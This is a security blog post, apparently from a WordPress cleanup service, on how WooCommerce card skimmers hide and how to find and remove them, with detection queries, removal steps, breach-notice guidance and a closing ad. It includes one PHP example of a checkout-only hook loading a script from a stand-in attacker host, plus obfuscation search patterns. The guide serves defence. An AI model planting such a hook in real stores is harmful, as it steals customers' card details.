---
title: "WooCommerce Credit Card Skimmer: How to Find and Remove It"
seoTitle: "WooCommerce Credit Card Skimmer: Find and Remove It"
description: "Customers reporting card fraud after buying from your WooCommerce store? Where Magecart-style skimmers hide, how to find and remove them, and what to do next."
date: 2027-01-14
category: Security
tags: [woocommerce security, card skimmer, magecart, wordpress malware, pci dss]
faq:
  - q: "What is a WooCommerce credit card skimmer?"
    a: "It is malicious code added to your store that copies card details as customers type them at checkout and sends them to the attacker. It is often called a Magecart attack. The store usually keeps working normally, so the owner does not notice until customers report fraud."
  - q: "Can a skimmer steal card details if I use Stripe or PayPal?"
    a: "It is harder, because the card fields sit inside the payment provider's own iframe. But attackers get round this by adding a fake card form to your checkout or redirecting to a fake payment page. Using hosted fields lowers the risk. It does not remove it."
  - q: "How do I know if my WooCommerce checkout has a skimmer?"
    a: "Common signs are customers reporting fraud after buying from you, extra card fields or a second payment step at checkout, unknown scripts or domains loading on the checkout page, and a warning from your bank, payment provider or host. Check the checkout in your browser's developer tools and search the database and files for injected scripts."
  - q: "Do I have to tell customers about a card skimming attack?"
    a: "Often yes. Under UK GDPR and EU GDPR you usually have to report a personal data breach to the regulator within 72 hours of finding it if it puts people at risk, and tell the people affected if the risk is high. Card theft usually counts. Tell your payment provider straight away too, and get legal advice for your exact situation."
  - q: "Will removing the skimmer stop it coming back?"
    a: "Only if you also close the way in. Change all passwords, remove unknown admin users, update or replace the plugin or theme that was exploited, and check for backdoors. Otherwise the attacker often puts the skimmer back within days."
---

**Quick answer:** A WooCommerce credit card skimmer is JavaScript or PHP that attackers hide in your store to copy card details at checkout. It usually sits in the database (`wp_options` or a post), in a theme or plugin file hooked to `wp_footer`, or in a fake card form added to the checkout page. Find it by checking the checkout in your browser's developer tools, then searching the database and files. Remove it, close the way in, and tell your payment provider straight away.

## Signs your store has a skimmer

Skimmers are built to stay quiet. The shop keeps taking orders, so the first sign is often from outside:

- Customers say their card was used fraudulently soon after buying from you.
- Your bank, payment provider or host emails you about a possible compromise.
- The checkout shows **card fields you did not add**, or a second "confirm payment" step.
- Some orders fail with an error, then the customer pays again and it works. Fake forms often do this on purpose.
- Your browser's developer tools show scripts loading from domains you do not recognise.
- A new admin user, plugin or file you did not create.

If you see any of these, treat it as a live incident. Every order placed now could be leaking a card.

## Where skimmers hide in WooCommerce

### 1. Injected JavaScript in the database

This is the most common place. Attackers store a `<script>` tag where WordPress prints it on every page, for example:

- the settings of a "header and footer scripts" plugin,
- a Custom HTML widget,
- theme options or the Customizer's Additional CSS/JS,
- the content of a page or a reusable block.

The code is usually obfuscated. Look for `atob(`, `eval(`, `String.fromCharCode`, long base64 strings, or URLs that look like analytics or CDN domains but are slightly wrong.

### 2. PHP hooked to wp_footer or the checkout

A few lines in `functions.php`, a plugin file or a must-use plugin (`wp-content/mu-plugins/`) can print the skimmer only on the checkout page:

```php
add_action( 'wp_footer', function () {
    if ( is_checkout() ) { echo '<script src="https://bad-domain.example/x.js"></script>'; }
} );
```

Because it only loads on checkout, the home page looks clean when you scan it.

### 3. Fake checkout fields

If your real gateway uses hosted fields (Stripe, PayPal, Square and similar), the skimmer cannot read them. So it adds its own card number, expiry and CVC fields, collects them, then hides them or shows a fake error. The real payment form then appears.

### 4. Server-side skimmers

Some malware hooks into WooCommerce order processing, such as `woocommerce_checkout_process`, and saves posted billing data to a file or sends it to a remote server. This is invisible in the browser. It matters most for gateways where card data passes through your server.

## How to find the skimmer

Take a full backup of files and database first. You may need it as evidence.

### Step 1: Inspect the checkout in a browser

1. Open your checkout in a private window with a product in the basket.
2. Open developer tools (F12) and go to the **Network** tab. Reload.
3. List every domain that loads a script. Anything that is not your site, your payment provider, or a tool you know you use is a suspect.
4. In the **Elements** tab, search for `input` fields with names like `cc_number`, `cardnumber` or `cvv` that are not inside your gateway's iframe.

### Step 2: Search the database

In phpMyAdmin or WP-CLI (`wp db query`), run these. Change `wp_` if your table prefix is different.

```sql
SELECT option_id, option_name FROM wp_options
WHERE option_value LIKE '%<script%'
   OR option_value LIKE '%atob(%'
   OR option_value LIKE '%eval(%'
   OR option_value LIKE '%fromCharCode%';

SELECT ID, post_title, post_type FROM wp_posts
WHERE post_content LIKE '%<script%' AND post_status = 'publish';
```

Some results will be legitimate, such as Google Analytics or a chat widget. Open each one and check the domain it loads.

### Step 3: Search the files

Over SSH, from the site root:

```bash
# Core and plugin files that differ from the official versions
wp core verify-checksums
wp plugin verify-checksums --all

# PHP files changed in the last 30 days
find . -name "*.php" -mtime -30 -not -path "./wp-content/cache/*"

# Checkout hooks and suspicious functions in themes, plugins and mu-plugins
grep -rnE "wp_footer|woocommerce_checkout|base64_decode|eval\(|gzinflate" wp-content --include=*.php
```

Premium plugins and themes are not covered by `verify-checksums`. Reinstall them from a fresh download instead of trusting the copy on the server.

### Step 4: Check users and access

```bash
wp user list --role=administrator
```

Remove any admin you do not recognise. Check your hosting panel for unknown FTP or SSH accounts too.

## How to remove it safely

1. **Put the store in maintenance mode** or turn off checkout while you clean. This stops new card theft.
2. Delete the injected script from the database row or file you found.
3. Reinstall WordPress core, WooCommerce and every plugin and theme from clean copies.
4. Delete unknown files in `mu-plugins`, `uploads` (there should be no PHP there) and the site root.
5. Change every password: WordPress admins, hosting, SFTP, database (then update `wp-config.php`), and payment gateway API keys.
6. Generate new WordPress salts in `wp-config.php`. This logs everyone out.
7. Find the way in. It is usually an outdated plugin, a nulled theme or a stolen admin password. Fix it, or the skimmer will come back.
8. Re-test the checkout in developer tools before turning payments back on.

For the wider clean-up steps, see [WordPress site hacked? What to do first](/blog/wordpress-site-hacked-what-to-do/).

## PCI DSS and telling people (UK, EU and beyond)

This is a general guide, not legal advice. Speak to a solicitor or data protection adviser about your case.

- **Payment provider and bank:** tell them straight away. They may ask for dates, logs and the number of affected orders. Your merchant agreement usually requires this.
- **PCI DSS:** almost every card merchant must follow it. Version 4.0.1 includes rules about controlling and monitoring scripts on payment pages. Ask your payment provider which self-assessment questionnaire applies to you and what they need after an incident.
- **UK GDPR and EU GDPR:** a skimmer is usually a personal data breach. You generally must report it to the regulator (the ICO in the UK, or your national authority in the EU) within 72 hours of becoming aware, unless it is unlikely to put people at risk. If the risk to people is high, which stolen card details usually are, you must also tell the affected customers without undue delay.
- **US customers:** most states have their own breach notice laws. The rules depend on where the customer lives.

Work out the time window from the date the code first appeared (file dates, database backups, server logs) to the date you removed it. Orders in that window are the ones at risk.

## How to prevent it

- Use a gateway with **hosted or iframe card fields**, so card data never touches your pages directly.
- Turn on two-factor login for every admin and shop manager.
- Keep WordPress, WooCommerce, plugins and themes updated, and never use nulled plugins.
- Add `define( 'DISALLOW_FILE_EDIT', true );` to `wp-config.php`.
- Use file integrity monitoring and a web application firewall.
- Add a Content Security Policy on the checkout that only allows known script domains.
- Check the scripts on your checkout page every month. It takes five minutes.

My [WordPress security hardening checklist](/blog/wordpress-security-hardening-checklist/) covers each of these in more detail.

## Found a skimmer, or not sure?

A skimmer on your checkout means customers are losing money right now. I clean hacked WooCommerce stores 24/7 for UK, US and European businesses. I remove the skimmer, find how it got in, close it, and give you a short report with the dates you need for your payment provider. You get a fixed price agreed before any work starts, and **no fix, no fee**. [Get emergency WooCommerce cleanup](/hacked-wordpress-repair/).
